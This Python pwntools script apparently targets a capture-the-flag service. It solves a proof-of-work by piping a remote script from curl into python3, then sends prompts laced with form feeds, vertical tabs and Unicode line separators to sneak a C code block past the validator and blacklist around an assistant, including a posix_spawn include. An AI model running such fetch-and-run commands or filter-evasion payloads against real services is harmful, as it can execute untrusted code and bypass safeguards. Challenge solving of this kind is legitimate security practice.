#!/usr/bin/env python3
"""Test form feed and special character payloads against remote server."""
import subprocess
import re
from pwn import *

context.log_level = 'info'

def solve_challenge(prompt, timeout_seconds=120):
    try:
        r = remote('34.23.133.46', 5000, timeout=30)

        # Receive PoW challenge
        data = r.recvuntil(b'Solution?', timeout=30).decode()
        print(f"Got PoW challenge...")

        # Extract the solver command
        match = re.search(r'python3.*solve\s+(\S+)', data)
        if match:
            pow_challenge = match.group(1)
            print(f"PoW challenge: {pow_challenge}")

            # Solve PoW
            cmd = f"curl -sSL https://goo.gle/kctf-pow | python3 - solve {pow_challenge}"
            result = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=60)
            solution = result.stdout.strip()
            print(f"PoW solution: {solution}")

            r.sendline(solution.encode())

        # Now send our prompt
        r.recvuntil(b'User: ', timeout=30)

        # Send the prompt bytes directly (handles special chars properly)
        if isinstance(prompt, str):
            prompt = prompt.encode('utf-8')
        r.sendline(prompt)

        # Get response
        response = r.recvall(timeout=timeout_seconds).decode('utf-8', errors='replace')
        r.close()
        return response
    except Exception as e:
        return f"ERROR: {e}"

# Test payloads with special characters
test_payloads = [
    # Form feed based payloads - these pass validation but splitlines() treats them as newlines
    (b'\x0c```c\x0cint main(){return 0;}\x0c```\x0c', 'Form feed code block'),
    (b'Here is code:\x0c```c\x0cint main(){return 0;}\x0c```', 'With text prefix'),

    # Vertical tab variants
    (b'\x0b```c\x0bint main(){return 0;}\x0b```\x0b', 'Vertical tab code block'),

    # Unicode line separators
    ('\u2028```c\u2028int main(){return 0;}\u2028```\u2028'.encode('utf-8'), 'Unicode line sep'),

    # Just the code block start
    (b'```c', 'Just triple backtick c'),
    (b'\x0c```c', 'FF then backtick c'),

    # Try posix_spawn code
    (b'\x0c```c\x0c#include <spawn.h>\x0cint main(){return 0;}\x0c```\x0c', 'With spawn include'),
]

for payload, desc in test_payloads:
    print(f"\n{'='*60}")
    print(f"Testing: {desc}")
    print(f"Payload repr: {repr(payload[:60])}")
    print('='*60)

    result = solve_challenge(payload)

    # Check what happened
    if "C Program detected" in result:
        print("*** SUCCESS! C code was detected and passed! ***")
        print(result)
        break
    elif "Missing C code" in result:
        # Show the assistant output
        lines = result.split('\n')
        for i, line in enumerate(lines):
            if 'Assistant:' in line:
                print(f"Assistant output: {lines[i:i+5]}")
                break
    elif "Blacklisted" in result:
        print("C code found but blacklisted!")
        print(result[:500])
    elif "GCC Error" in result:
        print("C code extracted but didn't compile!")
        print(result)
    else:
        print(f"Other result: {result[:300]}")
